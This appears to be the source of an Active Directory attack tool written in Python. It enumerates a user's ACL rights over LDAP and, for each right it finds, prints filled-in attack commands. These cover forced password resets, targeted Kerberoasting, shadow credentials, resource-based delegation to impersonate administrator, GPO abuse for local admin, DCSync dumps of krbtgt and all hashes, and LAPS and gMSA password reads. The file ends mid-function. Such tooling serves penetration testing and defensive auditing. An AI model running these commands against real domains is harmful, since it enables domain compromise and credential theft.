import ssl
from ldap3 import Server, ALL, Connection, NTLM, SUBTREE, Tls, SASL, KERBEROS
from impacket.ldap.ldaptypes import SR_SECURITY_DESCRIPTOR, LDAP_SID, ACCESS_ALLOWED_OBJECT_ACE, ACCESS_ALLOWED_ACE
from uuid import UUID
from uuid import UUID
import argparse
from rich.console import Console
from rich.tree import Tree
from rich.panel import Panel
from rich.table import Table
from rich.text import Text
from rich.theme import Theme
from rich.box import ROUNDED
from rich import box as rich_box

console = Console()

#https://learn.microsoft.com/en-us/windows/win32/secauthz/generic-access-rights
#https://www.0xczr.com/tools/ACL_cheatsheet/
#https://www.0xczr.com/tools/ACL_cheatsheet/#complete-acl-attack-matrix
GENERIC_ALL = 0x10000000
FULL_CONTROL_AD = 0x000f01ff
GENERIC_WRITE = 0x40000000
WRITE_OWNER = 0x00080000
WRITE_DACL = 0x00040000
CONTROL_ACCESS = 0x00000100
#DOMAIN_DN = 'DC=sansar,DC=local'
#victim_user = 'osman'
#target_user = 'irem' 

SPN_GUID = UUID("f3a64788-5306-11d1-a9c5-0000f80367c1")
User_Force_Change_Password = UUID("00299570-246d-11d0-a768-00aa006e0529")
DS_Replication_Get_Changes = UUID("1131f6aa-9c07-11d1-f79f-00c04fc2dcd2")
DS_Replication_Get_Changes_All = UUID("1131f6ad-9c07-11d1-f79f-00c04fc2dcd2")
Self_Membership = UUID("bf9679c0-0de6-11d0-a285-00aa003049e2")
#GMSA_PASSWORD_GUID = UUID("3ed48e12-8273-11d2-8da6-0000f8759a0f")
GMSA_PASSWORD_GUID = UUID("e362ed86-b728-0842-b27d-2dea7a9df218")  # msDS-ManagedPassword
GMSA_PASSWORD_GUID_ALT = UUID("{e362ed86-b728-0842-b27d-2dea7a9df218}")
def infer_netbios(domain):
    return domain.split('.')[0].upper()

def domain_to_dn(domain):
    return ','.join(f'DC={x}' for x in domain.split('.'))

#def users_to_groups(conn, base_dn, username):
    #conn.search(base_dn, f'(sAMAccountName={username})', attributes=['memberOf'])
    #if not conn.entries:
        #return [] # it will give nothing inside of member
    #groups = []

    #if hasattr(conn.entries[0], 'memberOf'):
        #for group_dn in conn.entries[0].memberOf.values:
            #groups.append(str(group_dn))
    #return groups
def users_to_groups(conn, base_dn, username):
    search_filter = f"(&(objectClass=group)(member:1.2.840.113556.1.4.1941:={base_dn.replace('DC=', 'CN=' + username + ',CN=Users,')}))"

    conn.search(base_dn, f'(sAMAccountName={username})', attributes=['distinguishedName'])
    if not conn.entries:
        return []
    user_dn = conn.entries[0].distinguishedName.value

    conn.search(base_dn, f'(member:1.2.840.113556.1.4.1941:={user_dn})', attributes=['distinguishedName'])

    groups = [str(entry.distinguishedName) for entry in conn.entries]
    return groups

def get_primary_group(conn, base_dn, victim_sid, user_entry):
    """Resolve the victim's primary group (primaryGroupID).

    memberOf / the member matching-rule never include the primary group, but
    BloodHound treats it as real membership (e.g. computers -> Domain
    Computers, RID 515). Without it we miss ACLs granted to Domain Computers,
    such as ReadGMSAPassword on gMSA accounts.
    Returns (sid, name) or None.
    """
    try:
        pgid = None
        try:
            # ldap3 raises LDAPAttributeError (not AttributeError) for missing attrs,
            # so plain hasattr() is unreliable here
            pgid = user_entry['primaryGroupID'].value
        except Exception:
            return None
        pgid = int(pgid)
        domain_sid = victim_sid.rsplit('-', 1)[0]
        pg_sid = f"{domain_sid}-{pgid}"
        name = None
        try:
            conn.search(base_dn, f'(objectSid={pg_sid})', attributes=['sAMAccountName'])
            if conn.entries:
                name = str(conn.entries[0].sAMAccountName)
        except Exception:
            pass
        if not name:
            name = f"RID-{pgid} (primary group)"
        return pg_sid, name
    except Exception:
        return None

def get_groups_sids(conn, base_dn, group_dns):
    groups_sids = {}

    for group_dn in group_dns:
        try:
            conn.search(group_dn, '(objectClass=group)', attributes=['sAMAccountName', 'objectSid'], search_scope='BASE')

            if conn.entries and hasattr(conn.entries[0], 'objectSid'):
                sid_bytes = conn.entries[0].objectSid.raw_values[0]
                sid = LDAP_SID(sid_bytes).formatCanonical()
                group_name = str(conn.entries[0].sAMAccountName)
                groups_sids[sid] = group_name
        except Exception:
            continue
    
    return groups_sids

def decode_mask(mask):
    rights = []

    if (mask & 0xf01ff) == 0xf01ff or (mask & GENERIC_ALL):
        return ["Full Control / Generic All"]
    
    if (mask & GENERIC_WRITE) == GENERIC_WRITE:
        rights.append("Generic Write")

    if mask & WRITE_DACL:
        rights.append("Write DACL (Modify Permissions)")
        
    if mask & WRITE_OWNER:
        rights.append("Write Owner (Take Ownership)")

    if mask & 0x00000100:
        rights.append("Extended Rights (Control Access)")

    if mask & 0x00000020:
        rights.append("Write Property (e.g., Member Add/Remove)")

    if mask & 0x00000001:
        rights.append("Create Child")

    if mask & 0x00000001:
        rights.append("Create Child")

    return rights

def _shell_quote(value):
    """Single-quote a value for printed hints (keeps values like HELPDESK01$ intact)."""
    value = str(value)
    return "'" + value.replace("'", "'\"'\"'") + "'"


def _bloodyad_base(domain, dc_ip, dc_fqdn, current_user, current_auth, is_hash=False, kerberos=False):
    """Build the common bloodyAD arguments from the active session's auth.

    Kerberos sessions get `-k`; a plaintext password is still passed with `-p`
    (bloodyAD requests a TGT with it). Hash/ccache-only Kerberos sessions omit
    `-p` and rely on KRB5CCNAME (the session ccache).
    """
    host = dc_fqdn if dc_fqdn else dc_ip
    parts = ["bloodyAD"]
    if kerberos:
        parts.append("-k")
    parts.extend(["--host", str(host), "-d", str(domain), "-u", _shell_quote(current_user)])
    if current_auth is not None and str(current_auth) != "" and (not kerberos or not is_hash):
        auth = f":{current_auth}" if is_hash else current_auth
        parts.extend(["-p", _shell_quote(auth)])
    return " ".join(parts)


def _impacket_auth(domain, current_user, current_auth, is_hash=False, kerberos=False):
    """Return (target argument, extra auth flags) for impacket owneredit/dacledit."""
    if kerberos:
        return _shell_quote(f"{domain}/{current_user}"), "-k -no-pass"
    if is_hash:
        return _shell_quote(f"{domain}/{current_user}"), f"-hashes :{current_auth}"
    if current_auth is None or str(current_auth) == "":
        return _shell_quote(f"{domain}/{current_user}"), ""
    return _shell_quote(f"{domain}/{current_user}:{current_auth}"), ""


def get_exploitation_hint(right, target, obj_type, domain, dc_ip, current_user, current_auth, dc_fqdn, target_fqdn, is_hash=False, gpo_id=None, kerberos=False):
    hints = []
    bloody_auth = f":{current_auth}" if is_hash else current_auth
    bloody_base = _bloodyad_base(domain, dc_ip, dc_fqdn, current_user, current_auth, is_hash, kerberos)
    qtarget = _shell_quote(target)
    quser = _shell_quote(current_user)
    impacket_target, impacket_flags = _impacket_auth(domain, current_user, current_auth, is_hash, kerberos)
    impacket_auth_suffix = f" {impacket_flags}" if impacket_flags else ""
    if not gpo_id:
        gpo_id = '<GPO-ID>'
    
    if right == "WriteSPN":
        #hints.append(("Kerberoasting (WriteSPN)", f"impacket-GetUserSPNs {domain}/{current_user} -request -dc-ip {dc_ip} -target-dn '{target}'"))
        hints.append(("Targeted Kerberoast", f"python3 targetedKerberoast.py -v -d '{domain}' -u '{current_user}' -p '{current_auth}' --dc-host {dc_fqdn if dc_fqdn else dc_ip}"))
    elif right == "User_Force_Change_Password":
        hints.append(("Force Change Password", f"{bloody_base} set password {qtarget} NewPassword123!"))
    elif right == "AddSelf (Self-Membership)" or right == "AddSelf(Self-Membership) - via SELF bit":
        hints.append(("Add Self to Group (impacket)", f"impacket-net group '{target}' {current_user} -add -domain -dc-ip {dc_ip}"))
        hints.append(("Add Self to Group (bloodyAD)", f"{bloody_base} add groupMember {qtarget} {quser}"))
    elif "Full Control" in right or "Generic All" in right:
        if obj_type == "user":
            hints.append(("Change Password (GenericAll)", f"{bloody_base} set password {qtarget} NewPassword123!"))
            hints.append(("Targeted Kerberoast", f"python3 targetedKerberoast.py -v -d '{domain}' -u '{current_user}' -p '{current_auth}'"))
            hints.append(("Shadow Credential Attack", f"certipy-ad shadow auto -u {current_user}@{domain} -p {current_auth} -target {target} -dc-ip {dc_ip}"))
        elif obj_type == "computer":
            hints.append(("Shadow Credentials", f"certipy-ad shadow auto -u {current_user}@{domain} -p {current_auth} -target {target} -dc-ip {dc_ip}"))
            hints.append(("RBCD Step 1: Add Computer", f"addcomputer.py -method LDAPS -computer-name 'ATTACKERSYSTEM$' -computer-pass 'Summer2018' -dc-host {dc_ip} -domain-netbios {domain} '{domain}/{current_user}:{current_auth}'"))
            hints.append(("RBCD Step 2: Write Delegation", f"rbcd.py -delegate-from 'ATTACKERSYSTEM$' -delegate-to '{target}' -action 'write' '{domain}/{current_user}:{current_auth}'"))
            hints.append(("RBCD Step 3: Get Service Ticket", f"getST.py -spn 'cifs/{target_fqdn}' -impersonate 'administrator' '{domain}/{current_user}:{current_auth}' -dc-ip {dc_ip}"))
            hints.append(("Note", f"If attacking the DC itself, use -spn 'cifs/{dc_fqdn}'"))
        elif obj_type == "group":
            hints.append(("Give genericall rights on group", f"{bloody_base} add genericAll {qtarget} {quser}"))
            hints.append(("Add group itself", f"{bloody_base} add groupMember {qtarget} {quser}"))
        elif obj_type == "gpo":
            hints.append(("GPO Abuse - Immediate Scheduled Task", f"python3 pyGPOAbuse.py '{domain}/{current_user}:{bloody_auth}' -gpo-id '{gpo_id}' -f -dc-ip {dc_ip}"))
            hints.append(("GPO Abuse - Add Local Admin", f"python3 pyGPOAbuse.py '{domain}/{current_user}:{bloody_auth}' -gpo-id '{gpo_id}' -localadmin -dc-ip {dc_ip}"))
            hints.append(("SharpGPOAbuse", f"SharpGPOAbuse.exe --AddLocalAdmin --UserAccount {current_user} --GPOName \"{target}\""))
    elif "Generic Write" in right or "GenericWrite" in right:
        if obj_type == "user":
            hints.append(("Targeted Kerberoast", f"python3 targetedKerberoast.py -v -d '{domain}' -u '{current_user}' -p '{current_auth}'"))
            hints.append(("Shadow Credential Attack", f"certipy-ad shadow auto -u {current_user}@{domain} -p {current_auth} -target {target} -dc-ip {dc_ip}"))
        elif obj_type == "computer":
            hints.append(("Shadow Credentials", f"certipy-ad shadow auto -u {current_user}@{domain} -p {current_auth} -target {target} -dc-ip {dc_ip}"))
            hints.append(("RBCD Step 1: Add Computer", f"addcomputer.py -method LDAPS -computer-name 'ATTACKERSYSTEM2$' -computer-pass 'Summer2019!' -dc-host {dc_fqdn} -domain-netbios {domain} '{domain}/{current_user}:{current_auth}'"))
            hints.append(("RBCD Step 2: Write Delegation", f"rbcd.py -delegate-from 'ATTACKERSYSTEM2$' -delegate-to '{target}' -action 'write' '{domain}/{current_user}:{current_auth}'"))
            hints.append(("RBCD Step 3: Get Service Ticket", f"getST.py -spn 'cifs/{target_fqdn}' -impersonate 'administrator' '{domain}/ATTACKERSYSTEM2$:Summer2019!'"))
        elif obj_type == "gpo":
            hints.append(("GPO Abuse - Immediate Scheduled Task", f"python3 pyGPOAbuse.py '{domain}/{current_user}:{bloody_auth}' -gpo-id '{gpo_id}' -f -dc-ip {dc_ip}"))
            hints.append(("GPO Abuse - Add Local Admin", f"python3 pyGPOAbuse.py '{domain}/{current_user}:{bloody_auth}' -gpo-id '{gpo_id}' -localadmin -dc-ip {dc_ip}"))
            hints.append(("SharpGPOAbuse", f"SharpGPOAbuse.exe --AddLocalAdmin --UserAccount {current_user} --GPOName \"{target}\""))
        #elif obj_type == "group":
            #hints.append(("Add Member to Group (GenericWrite)", f"impacket-net group '{target}' {current_user} -add -domain -dc-ip {dc_ip}"))
    elif "ReadGmsaPassword" in right:
        #hints.append(("Read GMSA Password (Option A)", f"bloodyAD --host {dc_fqdn} -d {domain} -u {current_user} -p {current_auth} get gmsaPassword {target}"))
        hints.append(("Read GMSA Password (built-in)", f"getgmsa {target}   # inside this ldap shell (tries Kerberos/LDAPS, then nxc)"))
        hints.append(("Read GMSA Password (gMSADumper)", f"python3 gMSADumper.py -u '{current_user}' -p '{current_auth}' -l {dc_fqdn} -d {domain}"))
        hints.append(("Read GMSA Password (Option B)", f"nxc ldap {dc_fqdn} -u {current_user} -p {current_auth} -d {domain} --gmsa"))
    elif right == "DS-Replication-Get-Changes" or right == "DS-Replication-Get-Changes-All":
        target_string = f"'{domain}/{current_user}@{dc_ip}'" if is_hash else f"'{domain}/{current_user}:{current_auth}@{dc_ip}'"
        hash_arg = f" -hashes :{current_auth}" if is_hash else ""
        hints.append(("DCSync (KRBTGT)", f"secretsdump.py {target_string}{hash_arg} -just-dc-user krbtgt"))
        hints.append(("DCSync (All Users)", f"secretsdump.py {target_string}{hash_arg} -just-dc"))
    elif "Extended Rights" in right:
        if obj_type == "user":
            hints.append(("Force Change Password (All Extended Rights)", f"{bloody_base} set password {qtarget} NewPassword123!"))
        elif obj_type == "computer":
            hints.append(("Read LAPS Password (Option A)", f"nxc smb {target_fqdn if target_fqdn else target} -u {current_user} -p {current_auth} --laps"))
            hints.append(("Read LAPS Password (Option B)", f"{bloody_base} get search --filter '(ms-mcs-admpwdexpirationtime=*)' --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime"))
    elif "Write DACL" in right or "WriteDACL" in right:
        if obj_type == "user":
            hints.append(("Grant FullControl (Option A)", f"dacledit.py -action 'write' -rights 'FullControl' -principal {quser} -target {qtarget} {impacket_target}{impacket_auth_suffix}"))
            hints.append(("Grant GenericAll (Option B)", f"{bloody_base} add genericAll {qtarget} {quser}"))
            hints.append(("After granting rights", f"python3 targetedKerberoast.py -v -d '{domain}' -u '{current_user}' -p '{current_auth}'\n{bloody_base} set password {qtarget} NewPassword123!\ncertipy-ad shadow auto -u {current_user}@{domain} -p {current_auth} -target {target} -dc-ip {dc_ip}"))
        elif obj_type == "computer":
            hints.append(("Grant FullControl (Option A)", f"dacledit.py -action 'write' -rights 'FullControl' -principal {quser} -target {qtarget} {impacket_target}{impacket_auth_suffix}"))
            hints.append(("Grant GenericAll (Option B)", f"{bloody_base} add genericAll {qtarget} {quser}"))
            hints.append(("After granting rights", f"certipy-ad shadow auto -u {current_user}@{domain} -p {current_auth} -target {target} -dc-ip {dc_ip}\naddcomputer.py -method LDAPS -computer-name 'ATTACKERSYSTEM5$' -computer-pass 'Summer2019!' -dc-host {dc_fqdn} -domain-netbios {domain} '{domain}/{current_user}:{current_auth}'\nrbcd.py -delegate-from 'ATTACKERSYSTEM5$' -delegate-to '{target}' -action 'write' '{domain}/{current_user}:{current_auth}'\ngetST.py -spn 'cifs/{target_fqdn}' -impersonate 'administrator' '{domain}/ATTACKERSYSTEM5$:Summer2019!'"))
        elif obj_type == "group":
            hints.append(("Grant GenericAll", f"{bloody_base} add genericAll {qtarget} {quser}"))
            hints.append(("Add Member to Group", f"{bloody_base} add groupMember {qtarget} {quser}"))
        elif obj_type == "gpo":
            hints.append(("WriteDACL on GPO - Grant GenericAll", f"dacledit.py -action 'write' -rights 'FullControl' -principal {quser} -target {qtarget} {impacket_target}{impacket_auth_suffix}"))
            hints.append(("Then GPO Abuse - Scheduled Task", f"python3 pyGPOAbuse.py '{domain}/{current_user}:{bloody_auth}' -gpo-id '{gpo_id}' -f -dc-ip {dc_ip}"))
            hints.append(("Then GPO Abuse - Add Local Admin", f"python3 pyGPOAbuse.py '{domain}/{current_user}:{bloody_auth}' -gpo-id '{gpo_id}' -localadmin -dc-ip {dc_ip}"))
    elif "Write Owner" in right or "WriteOwner" in right:
        owneredit = (
            f"owneredit.py -action write -new-owner {quser} -target {qtarget} "
            f"{impacket_target}{impacket_auth_suffix}"
        )
        dacledit = (
            f"dacledit.py -action 'write' -rights 'FullControl' -principal {quser} "
            f"-target {qtarget} {impacket_target}{impacket_auth_suffix}"
        )
        if obj_type == "user":
            hints.append(("Take Ownership (Step 1)", owneredit))
            hints.append(("Grant FullControl (Step 2)", dacledit))
            hints.append(("Reset Password (Step 3 - Option A)", f"{bloody_base} set password {qtarget} NewStrongPassword123!"))
            hints.append(("Shadow Credentials (Step 3 - Option B)", f"certipy-ad shadow auto -u {current_user}@{domain} -p {current_auth} -target {target} -dc-ip {dc_ip}"))
            hints.append(("bloodyAD-only path", "\n".join([
                f"{bloody_base} set owner {qtarget} {quser}",
                f"{bloody_base} add genericAll {qtarget} {quser}",
                f"{bloody_base} set password {qtarget} NewStrongPassword123!",
            ])))
        elif obj_type == "computer":
            hints.append(("Take Ownership (Step 1)", owneredit))
            hints.append(("Grant FullControl (Step 2)", dacledit))
            hints.append(("RBCD (Step 3)", f"addcomputer.py -method LDAPS -computer-name 'ATTACKERSYSTEM3$' -computer-pass 'Summer2020!' -dc-host {dc_fqdn} -domain-netbios {domain} '{domain}/{current_user}:{current_auth}'\nrbcd.py -delegate-from 'ATTACKERSYSTEM3$' -delegate-to '{target}' -action 'write' '{domain}/{current_user}:{current_auth}'\ngetST.py -spn 'cifs/{target_fqdn}' -impersonate 'administrator' '{domain}/ATTACKERSYSTEM3$:Summer2020!'"))
            hints.append(("bloodyAD path", "\n".join([
                f"{bloody_base} set owner {qtarget} {quser}",
                f"{bloody_base} add genericAll {qtarget} {quser}",
                "# If successful, proceed with RBCD escalation (Step 3 above)",
            ])))
        elif obj_type == "group":
            hints.append(("Take Ownership (Step 1)", owneredit))
            hints.append(("Grant FullControl (Step 2)", dacledit))
            hints.append(("Add Member to Group (Step 3)", f"{bloody_base} add groupMember {qtarget} {quser}"))
            hints.append(("bloodyAD-only path", "\n".join([
                f"{bloody_base} set owner {qtarget} {quser}",
                f"{bloody_base} add genericAll {qtarget} {quser}",
                f"{bloody_base} add groupMember {qtarget} {quser}",
            ])))
        elif obj_type == "gpo":
            hints.append(("Take Ownership (Step 1)", owneredit))
            hints.append(("Grant FullControl (Step 2)", dacledit))
            hints.append(("GPO Abuse (Step 3)", f"python3 pyGPOAbuse.py '{domain}/{current_user}:{bloody_auth}' -gpo-id '{gpo_id}' -f -dc-ip {dc_ip}"))
        else:
            hints.append(("Take Ownership (Step 1)", owneredit))
            hints.append(("Grant FullControl (Step 2)", dacledit))
            hints.append(("bloodyAD-only path", "\n".join([
                f"{bloody_base} set owner {qtarget} {quser}",
                f"{bloody_base} add genericAll {qtarget} {quser}",
            ])))

    return hints

def main(args=None):
    if args is None:
        parser = argparse.ArgumentParser(description='Enum ACL')
        parser.add_argument('-u', '--username', required=True, help='Username of victim')
        parser.add_argument('-p', '--password', help='Password of victim')
        parser.add_argument('-d', '--domain', required=True, help='domain')
        parser.add_argument('-dc-ip', '--dc-ip', required=True, help='domain')
        parser.add_argument('-dc-fqdn', '--dc-fqdn', help='DC FQDN (helpful for Kerberos)')
        parser.add_argument('-H', '--hash', help='NTLM hash (for PTH)')
        parser.add_argument('--ldaps', action='store_true', help='Use LDAPS')
        parser.add_argument('-k', '--kerberos', action='store_true', help='Use Kerberos auth (requires KRB5CCNAME)')

        args = parser.parse_args()
    netbios = infer_netbios(args.domain)
    base_dn = getattr(args, 'base_dn', None) or domain_to_dn(args.domain)

    kerberos_mode = getattr(args, 'kerberos', False)

    if getattr(args, 'conn', None) is not None:
        # Reuse an existing (already bound) session connection - keeps the auth
        # channel (e.g. sealed Kerberos sessions) instead of reconnecting
        conn = args.conn
        server = conn.server
        console.print(f"[bold green][+] Reusing existing session connection[/bold green]")
    elif kerberos_mode:
        # Kerberos auth: use existing ccache (KRB5CCNAME must be set)
        import os as _os
        if not _os.environ.get('KRB5CCNAME'):
            print("[-] KRB5CCNAME not set! Run connectk first or export KRB5CCNAME manually.")
            return
        try:
            # Kerberos needs DC hostname, not IP
            dc_hostname = args.dc_fqdn
            if not dc_hostname:
                tmp_server = Server(args.dc_ip, get_info=ALL)
                tmp_conn = Connection(tmp_server, auto_bind=True)
                dc_hostname = tmp_server.info.other.get('dnsHostName', [None])[0]
                tmp_conn.unbind()
            if not dc_hostname:
                dc_hostname = args.dc_ip
                print(f"[!] Could not resolve DC hostname, using IP")
            server = Server(dc_hostname, get_info=ALL)
            conn = Connection(server, authentication=SASL, sasl_mechanism=KERBEROS, auto_bind=True)
        except Exception as e:
            print(f"[-] Kerberos auth failed!: {e}")
            return
    else:
        if args.ldaps:
            tls = Tls(validate=ssl.CERT_NONE)
            server = Server(args.dc_ip, port=636, use_ssl=True, get_info=ALL, tls=tls)
        else:
            server = Server(args.dc_ip, get_info=ALL)
        try:
            if args.hash:
                lm = "aad3b435b51404eeaad3b435b51404ee"
                nt = args.hash
                conn = Connection(server, user=f"{netbios}\\{args.username}", password=f"{lm}:{nt}", authentication=NTLM, auto_bind=True)
            else:
                conn = Connection(server, user=f"{netbios}\\{args.username}", password=args.password, authentication=NTLM, auto_bind=True)
        except Exception as e:
            print(f"[-] Auth failed!: {e}")
            return
    console.print(f"[bold green][+] Connection Success![/bold green]")

    dc_fqdn = args.dc_fqdn
    if not dc_fqdn and server.info:
        for attr in ['dnsHostName', 'dNSHostName']:
            if attr in server.info.other:
                val = server.info.other[attr]
                dc_fqdn = str(val[0]) if isinstance(val, (list, tuple)) else str(val)
                break
    if not dc_fqdn:
        dc_fqdn = args.dc_ip

    conn.search(base_dn, f'(sAMAccountName={args.username})', attributes=['objectSid', 'primaryGroupID'])

    if not conn.entries:
        console.print(f"[bold red][-] Could not find: {args.username}[/bold red]")
        # The account may live in a trusted domain (e.g. forest trust) and
        # simply not exist in this DC's naming context
        try:
            conn.search(f'CN=System,{base_dn}', '(objectClass=trustedDomain)', attributes=['name'])
            if conn.entries:
                names = ', '.join(str(e.name) for e in conn.entries)
                console.print(f"[yellow][!] This DC hosts no account '{args.username}'. "
                              f"Trusted domains: {names} - the account may live there.[/yellow]")
        except Exception:
            pass
        return

    # conn.entries gets overwritten by every later search -> keep a reference
    victim_entry = conn.entries[0]
    victim_sid = LDAP_SID(victim_entry.objectSid.raw_values[0]).formatCanonical()

    victim_groups = users_to_groups(conn, base_dn, args.username)
    groups_sids = get_groups_sids(conn, base_dn, victim_groups)

    primary_group = get_primary_group(conn, base_dn, victim_sid, victim_entry)
    if primary_group and primary_group[0] not in groups_sids:
        groups_sids[primary_group[0]] = primary_group[1]

    group_tree = Tree(f"[bold blue]Groups for {args.username}[/bold blue]", guide_style="bold bright_black")
    for sid, name in groups_sids.items():
        group_tree.add(f"[cyan]{name}[/cyan] [dim]({sid})[/dim]")
    console.print(group_tree)
    console.print("")

    #if groups_sids:
        #for sid, name in groups_sids.items():
            #print(f"-{name} ({sids})")

    all_victim_sids = {victim_sid: f"{args.username} (direct)"}
    #all_victim_sids.append(groups_sids)

    for sid, name in groups_sids.items():
        all_victim_sids[sid] = f"{name} (group)"
    #user_filter = '(&(objectClass=person)(objectClass=user))'
    controls = [('1.2.840.113556.1.4.801', True, b'\x30\x03\x02\x01\x07')]
    principal_filter = '(|(objectClass=user)(objectClass=group)(objectClass=computer)(objectClass=msDS-GroupManagedServiceAccount)(objectClass=organizationalUnit)(objectClass=groupPolicyContainer)(objectClass=domain))'
    #principal_filter = '(|(objectClass=user)(objectClass=group)(objectClass=computer)(objectClass=msDS-GroupManagedServiceAccount))'
    #principal_filter = '(|(objectClass=user)(objectClass=group)(objectClass=computer))'
    #principal_filter = '(|(objectClass=user)(objectClass=group)(objectClass=computer)(objectClass=msDS-GroupManagedServiceAccount))'
    conn.search(base_dn, principal_filter, attributes=['sAMAccountName', 'nTSecurityDescriptor', 'objectClass', 'dNSHostName', 'msDS-GroupMSAMembership', 'displayName', 'gPCFileSysPath', 'distinguishedName', 'name'], controls=controls)
    #if not conn.entries:
        #print(f"[-] Could not find: {target_user}")
        #exit()
   # print("\n[DEBUG] Checking for GMSA accounts.....")
    #for entry in conn.entries:
        #if hasattr(entry, 'objectClass'):
            #obj_classes = entry.objectClass.values
            #if "msDS-GroupManagedServiceAccount" in obj_classes:
                #print(f"Found GMSA: {entry.sAMAccountName}")
    #print("[DEBUG] Done checking GMSAs\n")
    found = False # never delete this!!!!!!!!!!!!!!!!

    for entry in conn.entries:
        target_name = str(entry.sAMAccountName) if hasattr(entry, 'sAMAccountName') and entry.sAMAccountName else None
        if not target_name and hasattr(entry, 'displayName') and entry.displayName:
            target_name = str(entry.displayName)
        if not target_name and hasattr(entry, 'name') and entry.name:
            target_name = str(entry.name)
        if not target_name:
            continue
        if target_name.lower() == args.username.lower():
            continue
            
        entry_found = False

        obj_classes = entry.objectClass.values if hasattr(entry, 'objectClass') else []
        obj_type = "user"
        if "msDS-GroupManagedServiceAccount" in obj_classes:
            obj_type = "gmsa"
        elif "computer" in obj_classes:
            obj_type = "computer"
        elif "group" in obj_classes:
            obj_type = "group"
        elif "organizationalUnit" in obj_classes:
            obj_type = "ou"
        elif "groupPolicyContainer" in obj_classes:
            obj_type = "gpo"
        elif "domain" in obj_classes or "domainDNS" in obj_classes:
            obj_type = "domain"
        
        target_fqdn = str(entry.dNSHostName) if hasattr(entry, 'dNSHostName') else target_name
        if target_fqdn.endswith('$'):
            target_fqdn = target_fqdn[:-1] + "." + args.domain

        # Extract GPO ID from distinguishedName (e.g. CN={31B2F340-016D-11D2-945F-00C04FB984F9},CN=Policies,...)
        gpo_id = None
        if obj_type == "gpo" and hasattr(entry, 'distinguishedName') and str(entry.distinguishedName):
            dn_str = str(entry.distinguishedName)
            import re
            gpo_match = re.search(r'\{([0-9A-Fa-f\-]+)\}', dn_str)
            if gpo_match:
                gpo_id = gpo_match.group(1)

        # Create a tree for this user
        if obj_type == "gpo" and gpo_id:
            user_tree = Tree(f"[bold blue]{args.username}[/bold blue] -> [bold red]{target_name}[/bold red] ([yellow]{obj_type}[/yellow]) [dim]GPO-ID: {gpo_id}[/dim]", guide_style="bold bright_black")
        else:
            user_tree = Tree(f"[bold blue]{args.username}[/bold blue] -> [bold red]{target_name}[/bold red] ([yellow]{obj_type}[/yellow])", guide_style="bold bright_black")

        # GMSA msDS-GroupMSAMembership check
        if obj_type == "gmsa" and 'msDS-GroupMSAMembership' in entry:
            try:
                gmsa_sd = SR_SECURITY_DESCRIPTOR(data=entry['msDS-GroupMSAMembership'].raw_values[0])
                for gmsa_ace in gmsa_sd['Dacl'].aces:
                    gmsa_trustee_sid = gmsa_ace['Ace']['Sid'].formatCanonical()
                    if gmsa_trustee_sid in all_victim_sids:
                        src = "DIRECT" if gmsa_trustee_sid == victim_sid else "VIA GROUP"
                        via = all_victim_sids[gmsa_trustee_sid]
                        
                        # Create rights table
                        rights_table = Table(box=ROUNDED, show_header=False, show_edge=False, pad_edge=False)
                        rights_table.add_column("Property", style="bold cyan")
                        rights_table.add_column("Value", style="white")
                        
                        rights_table.add_row("Rights", "ReadGmsaPassword (via msDS-GroupMSAMembership)")
                        rights_table.add_row("Mask", hex(gmsa_ace['Ace']['Mask']['Mask']))
                        rights_table.add_row("Via", f"{via} ({src})")
                        
                        ace_node = user_tree.add(Panel(rights_table, title=f"[bold green]GMSA Rights[/bold green]", border_style="green"))

                        auth_val = args.hash if args.hash else args.password
                        is_hash = True if args.hash else False
                        hints = get_exploitation_hint("ReadGmsaPassword", target_name, obj_type, args.domain, args.dc_ip, args.username, auth_val, dc_fqdn, target_fqdn, is_hash, gpo_id=gpo_id, kerberos=getattr(args, 'kerberos', False))
                        
                        
                        if hints:
                            exploit_panel = Table(box=rich_box.MINIMAL, show_header=False, pad_edge=False)
                            exploit_panel.add_column(no_wrap=True)
                            for name, cmd in hints:
                                exploit_panel.add_row(f"[bold red][!][/bold red] [bold white]{name}[/bold white]")
                                exploit_panel.add_row(f"      [dim]{cmd}[/dim]")
                                exploit_panel.add_row("") 
                            ace_node.add(Panel(exploit_panel, title="[bold red]Exploitation Hints[/bold red]", border_style="red"))
                        
                        entry_found = True
            except Exception:
                pass

        if 'nTSecurityDescriptor' not in entry:
            continue


        if 'nTSecurityDescriptor' in entry:
            try:
                sd = SR_SECURITY_DESCRIPTOR(data=entry.nTSecurityDescriptor.raw_values[0])
                if sd['Dacl']:
                    for ace in sd['Dacl'].aces:
                        try:
                            trustee_sid = ace['Ace']['Sid'].formatCanonical()
                            mask = ace['Ace']['Mask']['Mask']
                        except:
                            continue

                        if trustee_sid in all_victim_sids:
                            ace_found = False
                            rights = []
                            
                            # Standard rights checks
                            if (mask & GENERIC_ALL) == GENERIC_ALL or (mask & FULL_CONTROL_AD) == FULL_CONTROL_AD:
                                rights.append("Full Control / Generic All")
                            if (mask & GENERIC_WRITE) == GENERIC_WRITE:
                                rights.append("Generic Write")
                            if (mask & 0x00000020) == 0x00000020:
                                rights.append("Write Property (e.g., Member Add/Remove)")

                            if mask & WRITE_DACL:
                                rights.append("Write DACL (Modify Permissions)")
                                
                            if mask & WRITE_OWNER:
                                rights.append("Write Owner (Take Ownership)")

                            if mask & 0x00000100:
                                rights.append("Extended Rights (Control Access)")

                            if ace['AceType'] == ACCESS_ALLOWED_OBJECT_ACE.ACE_TYPE and (ace['Ace']['Flags'] & ACCESS_ALLOWED_OBJECT_ACE.ACE_OBJECT_TYPE_PRESENT):
                                try:
                                    obj_guid = UUID(bytes_le=ace['Ace']['ObjectType'])
                                    if obj_guid == User_Force_Change_Password:
                                        rights.append("User_Force_Change_Password")
                                    elif obj_guid == Self_Membership:
                                        rights.append("AddSelf (Self-Membership) - via SELF bit")
                                    elif obj_guid == DS_Replication_Get_Changes:
                                        rights.append("DS-Replication-Get-Changes")
                                    elif obj_guid == DS_Replication_Get_Changes_All:
                                        rights.append("DS-Replication-Get-Changes-All")
                                except:
                                    pass

                            if rights:
                                src = "DIRECT" if trustee_sid == victim_sid else "VIA GROUP"
                                via = all_victim_sids[trustee_sid]
                                
                                # Create rights table
                                rights_table = Table(box=ROUNDED, show_header=False, show_edge=False, pad_edge=False)
                                rights_table.add_column("Property", style="bold cyan")
                                rights_table.add_column("Value", style="white")
                                
                                rights_table.add_row("Rights", ", ".join(rights))
                                rights_table.add_row("Mask", hex(mask))
                                rights_table.add_row("Via", f"{via} ({src})")
                                
                                ace_node = user_tree.add(Panel(rights_table, title=f"[bold green]ACE Found[/bold green]", border_style="green"))
                                
                                unique_hints = {}
